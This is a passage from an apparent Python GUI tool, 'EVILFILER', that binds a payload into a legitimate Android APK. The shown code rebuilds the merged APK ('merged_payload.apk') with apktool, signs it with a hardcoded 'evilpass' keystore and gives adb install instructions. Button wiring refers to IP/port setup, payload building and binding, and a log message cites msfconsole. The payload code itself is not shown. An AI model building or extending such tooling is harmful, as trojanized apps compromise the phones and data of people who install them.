    cmd = f"apktool b '{extracted_original_app}' -o '{final_merged_apk}' --use-aapt2"
    append_colored_log("[*] Executing APK recompilation with advanced tools...\n", "#ff6b6b")
    
    runner = CommandRunner(cmd)
    connect_spinner_to_runner(runner)
    runner.output_signal.connect(lambda msg: filter_and_log(msg))
    runner.finished_signal.connect(lambda: on_binding_complete())
    running_threads.append(runner)
    runner.start()

def on_binding_complete():
    """Handle binding completion"""
    global binding_in_progress, final_merged_apk
    
    import os
    
    binding_progress_label.setText("Processing: 100%")
    
    if os.path.exists(final_merged_apk):
        logs_display.appendPlainText(f"\n[+] BINDING SUCCESSFUL!\n")
        logs_display.appendPlainText(f"[+] Merged APK: {final_merged_apk}\n")
        logs_display.appendPlainText(f"[+] File size: {os.path.getsize(final_merged_apk)} bytes\n")
        logs_display.appendPlainText("\n[*] NOTE: The APK is unsigned. You need to sign it before installing.\n")
        logs_display.appendPlainText("[*] Use a signing tool or the signing command in msfconsole.\n")
        
        binding_status_label.setText("Status: ✓ BINDING COMPLETE - APK ready at ~/Desktop/EVILFILER_BUILD/merged_payload.apk")
        binding_status_label.setStyleSheet("color: #00ff99; padding: 10px; background-color: #003d00; border-radius: 3px;")
        
        start_binding_btn.setText("✓ BINDING COMPLETE")
        start_binding_btn.setStyleSheet("""
            QPushButton {
                background-color: #003d00;
                color: #00ff99;
                border: 2px solid #00ff99;
                border-radius: 3px;
                padding: 10px;
                font-weight: bold;
                letter-spacing: 2px;
            }
        """)
    else:
        logs_display.appendPlainText(f"\n[!] BINDING FAILED!\n")
        logs_display.appendPlainText(f"[!] Merged APK not found: {final_merged_apk}\n")
        
        binding_status_label.setText("Status: ✗ BINDING FAILED - Check logs for details")
        binding_status_label.setStyleSheet("color: #ff4444; padding: 10px; background-color: #330000; border-radius: 3px;")
        
        start_binding_btn.setEnabled(True)
    
    binding_in_progress = False
    
    # Show signing panel and enable signing button
    check_req_panel.hide()
    ip_port_panel.hide()
    apk_build_panel.hide()
    binding_panel.show()
    signing_panel.show()
    
    start_signing_btn.setEnabled(True)
    start_signing_btn.setStyleSheet("""
        QPushButton {
            background-color: #330099;
            color: #ffffff;
            border: 2px solid #9933ff;
            border-radius: 5px;
            padding: 10px;
            font-weight: bold;
            letter-spacing: 2px;
        }
        QPushButton:hover {
            background-color: #9933ff;
            color: #ffffff;
        }
        QPushButton:pressed {
            background-color: #6600ff;
            color: #ffffff;
        }
    """)
    
    logs_display.appendPlainText("\n[*] Signing panel activated! You can now proceed to sign the APK.\n")

def generate_keystore():
    """Generate a keystore for signing APK"""
    import os
    
    home_dir = os.path.expanduser("~")
    keystore_path = os.path.join(home_dir, ".evilfiler_keystore.jks")
    
    # If keystore exists, proceed directly to signing
    if os.path.exists(keystore_path):
        logs_display.appendPlainText("[+] Using existing keystore\n")
        sign_apk_with_jarsigner(keystore_path)
        return
    
    logs_display.appendPlainText("[*] Generating new keystore...\n")
    signing_progress_label.setText("⏳ Generating keystore...")
    
    # Create keystore with keytool
    keytool_cmd = f"keytool -genkey -v -keystore '{keystore_path}' -keyalg RSA -keysize 2048 -validity 10000 -alias evilfiler -storepass evilpass -keypass evilpass -dname 'CN=EVILFILER,O=Evil,C=XX'"
    
    runner = CommandRunner(keytool_cmd)
    connect_spinner_to_runner(runner)
    runner.output_signal.connect(lambda msg: filter_and_log(msg))
    runner.finished_signal.connect(lambda: sign_apk_with_jarsigner(keystore_path))
    running_threads.append(runner)
    runner.start()

def sign_apk_with_jarsigner(keystore_path):
    """Sign the APK using jarsigner"""
    global final_merged_apk
    
    import os
    
    # Validate that we have a merged APK to sign
    if not final_merged_apk or not os.path.exists(final_merged_apk):
        logs_display.appendPlainText("[!] Error: No merged APK found. Please complete binding first.\n")
        append_colored_log("[!] Error: APK file not found at: " + str(final_merged_apk) + "\n", "#ff6b6b")
        signing_progress_label.setText("✗ Error: Missing APK file")
        return
    
    signing_progress_label.setText("⏳ Signing APK with jarsigner...")
    signing_status_label.setText("Status: Signing APK with private key...")
    
    logs_display.appendPlainText("\n[*] Signing merged APK...\n")
    append_colored_log("[*] Executing APK signing process...\n", "#9933ff")
    
    signed_apk = final_merged_apk.replace('.apk', '-signed.apk')
    
    # Sign with jarsigner using -signedjar flag to create output file
    jarsigner_cmd = f"jarsigner -verbose -sigalg SHA1withRSA -digestalg SHA1 -keystore '{keystore_path}' -storepass evilpass -keypass evilpass -signedjar '{signed_apk}' '{final_merged_apk}' evilfiler"
    
    logs_display.appendPlainText(f"[*] Signed APK will be: {signed_apk}\n")
    
    runner = CommandRunner(jarsigner_cmd)
    connect_spinner_to_runner(runner)
    runner.output_signal.connect(lambda msg: filter_and_log(msg))
    runner.finished_signal.connect(lambda: verify_apk_signature(signed_apk))
    running_threads.append(runner)
    runner.start()

def verify_apk_signature(signed_apk_path):
    """Verify APK signature"""
    
    signing_progress_label.setText("⏳ Verifying signature...")
    signing_status_label.setText("Status: Verifying APK signature...")
    
    logs_display.appendPlainText("\n[*] Verifying APK signature...\n")
    append_colored_log("[*] Verifying signature with jarsigner...\n", "#9933ff")
    
    # Verify signature on the signed APK
    verify_cmd = f"jarsigner -verify -verbose '{signed_apk_path}'"
    
    runner = CommandRunner(verify_cmd)
    connect_spinner_to_runner(runner)
    runner.output_signal.connect(lambda msg: filter_and_log(msg))
    runner.finished_signal.connect(lambda: on_signing_complete(signed_apk_path))
    running_threads.append(runner)
    runner.start()

def on_signing_complete(signed_apk_path):
    """Handle signing completion"""
    import os
    
    if os.path.exists(signed_apk_path):
        signing_progress_label.setText("✓ Signing complete!")
        logs_display.appendPlainText(f"\n[+] APK successfully signed: {signed_apk_path}\n")
        append_colored_log(f"[+] Final signed APK: {signed_apk_path}\n", "#00ff99")
    else:
        signing_progress_label.setText("✗ Signing failed!")
        logs_display.appendPlainText(f"\n[!] Signed APK not found: {signed_apk_path}\n")
        append_colored_log(f"[!] Error: Signed APK file was not created\n", "#ff6b6b")
    
    if os.path.exists(final_merged_apk):
        logs_display.appendPlainText(f"\n[+] APK SIGNING SUCCESSFUL!\n")
        logs_display.appendPlainText(f"[+] Signed APK: {final_merged_apk}\n")
        logs_display.appendPlainText(f"[+] File size: {os.path.getsize(final_merged_apk)} bytes\n")
        logs_display.appendPlainText("\n[+] Your APK is now ready for installation on Android devices!\n")
        logs_display.appendPlainText("[+] Use ADB or a file manager to install: adb install -r " + final_merged_apk + "\n")
        
        signing_status_label.setText("Status: ✓ SIGNING COMPLETE - APK ready for installation!")
        signing_status_label.setStyleSheet("color: #ffffff; padding: 12px; background-color: #00ff99; border-radius: 5px; color: #001a33; letter-spacing: 0.5px;")
        
        start_signing_btn.setText("✓ SIGNING COMPLETE")
        start_signing_btn.setStyleSheet("""
            QPushButton {
                background-color: #003d00;
                color: #00ff99;
                border: 2px solid #00ff99;
                border-radius: 5px;
                padding: 10px;
                font-weight: bold;
                letter-spacing: 2px;
            }
        """)
    else:
        logs_display.appendPlainText(f"\n[!] APK SIGNING FAILED!\n")
        logs_display.appendPlainText(f"[!] APK not found: {final_merged_apk}\n")
        
        signing_status_label.setText("Status: ✗ SIGNING FAILED - Check logs for details")
        signing_status_label.setStyleSheet("color: #ff4444; padding: 10px; background-color: #330000; border-radius: 3px;")
        
        start_signing_btn.setEnabled(True)

start_building_btn.clicked.connect(show_build_screen)
check_req_btn.clicked.connect(lambda: check_req_panel.show())
start_check_btn.clicked.connect(check_requirements)
select_files_btn.clicked.connect(show_ip_port_panel)
auto_analyze_btn.clicked.connect(auto_analyze)
confirm_network_btn.clicked.connect(confirm_network_config)
select_apk_btn.clicked.connect(select_original_apk)
start_building_payload_btn.clicked.connect(build_payload)
payload_name_input.textChanged.connect(lambda: check_building_ready())
start_binding_btn.clicked.connect(start_binding)
start_signing_btn.clicked.connect(lambda: generate_keystore())

# Hide build screen and check panel initially
build_widget.hide()
check_req_panel.hide()

# Apply stylesheet to window
window.setStyleSheet("""
    QWidget {
        background-color: #0a0d12;
        background-image: repeating-linear-gradient(
            0deg,
            rgba(0, 255, 200, 0.02) 0px,
            rgba(0, 255, 200, 0.02) 1px,
            transparent 1px,
            transparent 2px
        );
        font-family: 'Courier New';
    }
    QLineEdit {
        selection-background-color: #00ffcc;
        selection-color: #000000;
    }
    QInputDialog QLineEdit {
        background-color: #050709;
        color: #00ff99;
        border: 2px solid #00ffcc;
        border-radius: 3px;
        padding: 5px;
        font-size: 10pt;
    }
    QMessageBox {
        background-color: #0a0d12;
    }
    QMessageBox QLabel {
        color: #00ffcc;
    }
""")

window.show()
print("[+] Window displayed!")

sys.exit(app.exec())
